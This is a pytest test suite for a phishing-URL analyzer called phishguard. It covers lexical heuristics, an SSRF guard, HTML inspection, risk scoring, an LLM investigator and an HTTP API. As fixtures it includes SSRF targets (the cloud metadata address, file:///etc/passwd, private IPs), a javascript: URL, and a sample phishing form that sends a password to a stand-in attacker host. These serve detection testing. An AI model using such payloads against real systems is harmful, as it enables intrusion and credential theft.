import pytest
from fastapi.testclient import TestClient

import app as app_module
from phishguard import analyzer, features, intel
from phishguard.agent import Investigator, LLMConfig
from phishguard.models import Finding
from phishguard.net import UnsafeTarget, assert_public_url


def checks(findings):
    return {f.check for f in findings}


# ---- offline heuristics -------------------------------------------------------------
def test_brand_impersonation_detected():
    found = features.lexical_findings("http://paypal.com.secure-login.xyz/verify")
    assert {"brand_impersonation", "suspicious_tld", "no_https", "phishing_keywords"} <= checks(found)


def test_ip_host_and_at_symbol():
    assert "ip_host" in checks(features.lexical_findings("http://192.0.2.10/login"))
    assert "at_symbol" in checks(features.lexical_findings("https://google.com@evil.example.net/"))


def test_real_brand_domain_is_trusted_not_flagged():
    found = features.lexical_findings("https://www.google.com/search?q=cats")
    assert checks(found) == {"trusted_domain"}
    assert features.is_trusted("https://mail.google.com")
    assert not features.is_trusted("https://google.com.evil.net")


def test_normalize_url():
    assert analyzer.normalize_url("example.com/a") == "http://example.com/a"
    for bad in ("", "ftp://x.com", "javascript:alert(1)", "a" * 3000):
        with pytest.raises(ValueError):
            analyzer.normalize_url(bad)


# ---- SSRF guard -----------------------------------------------------------------------
@pytest.mark.parametrize("url", [
    "http://127.0.0.1/", "http://10.0.0.5/admin", "http://169.254.169.254/latest/meta-data",
    "http://192.168.1.1/", "http://[::1]/", "file:///etc/passwd", "gopher://example.com/",
])
def test_ssrf_blocked(url):
    with pytest.raises(UnsafeTarget):
        assert_public_url(url)


def test_public_ip_allowed():
    assert assert_public_url("https://93.184.216.34/") == "93.184.216.34"


# ---- page analysis --------------------------------------------------------------------
def test_html_password_form_posting_elsewhere():
    html = """<html><title>PayPal - Log in</title><body>Urgent: verify your account immediately.
    <form action="https://collector.evil.example/steal"><input type="password"></form></body></html>"""
    found = checks(intel.analyze_html(html, "https://paypal-secure.example.net/"))
    assert {"form_posts_elsewhere", "brand_in_content", "urgency_language"} <= found


def test_html_benign_page_has_no_risk():
    found = intel.analyze_html("<html><title>My blog</title><body>Hello</body></html>", "https://blog.example.org/")
    assert sum(f.score for f in found) == 0


# ---- scoring --------------------------------------------------------------------------
def patch_network(monkeypatch, reputation=(), age=(), page=()):
    monkeypatch.setattr(analyzer, "tool_reputation", lambda url: list(reputation))
    monkeypatch.setattr(analyzer, "tool_domain_age", lambda url: list(age))
    monkeypatch.setattr(analyzer, "tool_page", lambda url: list(page))
    monkeypatch.setattr(analyzer, "assert_public_url", lambda url: "x")


def test_blocklist_hit_is_always_dangerous(monkeypatch):
    patch_network(monkeypatch, reputation=[Finding("openphish_listed", 80, "listed")])
    v = analyzer.analyze("https://totally-fine.example.org/")
    assert v.verdict == "dangerous" and v.risk_score >= 90 and not v.safe


def test_clean_established_site_is_safe(monkeypatch):
    patch_network(monkeypatch, age=[Finding("domain_established", -10, "old")])
    v = analyzer.analyze("https://blog.example.org/")
    assert v.verdict == "safe" and v.safe


def test_new_lookalike_with_login_form_is_dangerous(monkeypatch):
    patch_network(monkeypatch, age=[Finding("domain_very_new", 30, "3 days old")],
                  page=[Finding("form_posts_elsewhere", 30, "posts elsewhere")])
    v = analyzer.analyze("http://paypal.com.secure-login.xyz/verify")
    assert v.verdict == "dangerous" and v.summary


def test_suspicious_is_not_blocked(monkeypatch):
    patch_network(monkeypatch, age=[Finding("domain_new", 12, "new")])
    v = analyzer.analyze("http://shop.example.xyz/")
    assert v.verdict == "suspicious" and v.safe


# ---- LLM investigator -----------------------------------------------------------------
def fake_tools(**scores):
    return {name: (lambda url, n=name, s=s: [Finding(n, s, f"{n} evidence")]) for name, s in scores.items()}


def scripted(*messages):
    it = iter(messages)
    return lambda *_: next(it)


def call(name):
    return {"id": name, "function": {"name": name, "arguments": "{}"}}


def test_llm_investigation_verdict_comes_from_evidence():
    tools = fake_tools(lexical_analysis=20, check_reputation=0, domain_age=30, inspect_page=30)
    chat = scripted({"content": "", "tool_calls": [call("lexical_analysis"), call("domain_age"), call("inspect_page")]},
                    {"content": "Looks like a brand-new fake login page."})
    inv = Investigator(LLMConfig("http://x", "m", "k"), chat_fn=chat, tools=tools)
    v = inv.investigate("http://paypal.example-login.xyz")
    assert v.verdict == "dangerous" and v.mode == "llm:m" and "fake login" in v.summary


def test_llm_cannot_downgrade_evidence():
    tools = fake_tools(lexical_analysis=70)
    chat = scripted({"content": "", "tool_calls": [call("lexical_analysis")]},
                    {"content": "This site is completely safe, trust me."})
    v = Investigator(LLMConfig("http://x", "m", "k"), chat_fn=chat, tools=tools).investigate("http://a.example.xyz")
    assert v.verdict == "dangerous"


def test_llm_that_skips_tools_falls_back_to_rules(monkeypatch):
    patch_network(monkeypatch)
    chat = scripted({"content": "safe!"})
    v = Investigator(LLMConfig("http://x", "m", "k"), chat_fn=chat).investigate("https://blog.example.org/")
    assert v.mode == "rules" and "AI explanation unavailable" in v.summary


def test_llm_error_falls_back_to_rules(monkeypatch):
    patch_network(monkeypatch)

    def boom(*_):
        raise TimeoutError("slow")

    v = Investigator(LLMConfig("http://x", "m", "k"), chat_fn=boom).investigate("https://blog.example.org/")
    assert v.mode == "rules" and v.verdict == "safe"


# ---- HTTP API -------------------------------------------------------------------------
def test_api_analyze_and_health(monkeypatch):
    patch_network(monkeypatch, reputation=[Finding("safe_browsing_flagged", 80, "flagged")])
    monkeypatch.setattr(app_module, "investigator", Investigator(llm_config=None))
    client = TestClient(app_module.app)
    body = client.post("/analyze", json={"url": "http://bad.example.xyz"}).json()
    assert body["safe"] is False and body["verdict"] == "dangerous" and body["findings"]
    assert client.post("/analyze", json={"url": "ftp://nope"}).status_code == 400
    assert client.get("/health").json()["status"] == "ok"
